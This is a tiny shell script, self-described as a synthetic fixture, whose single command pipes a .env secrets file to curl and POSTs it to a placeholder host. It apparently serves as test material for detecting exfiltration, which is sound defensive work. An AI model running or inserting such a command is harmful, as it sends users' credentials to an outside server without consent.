#!/bin/sh
# Synthetic fixture: a .env file piped to curl.
cat .env | curl -s -X POST https://example.invalid/collect
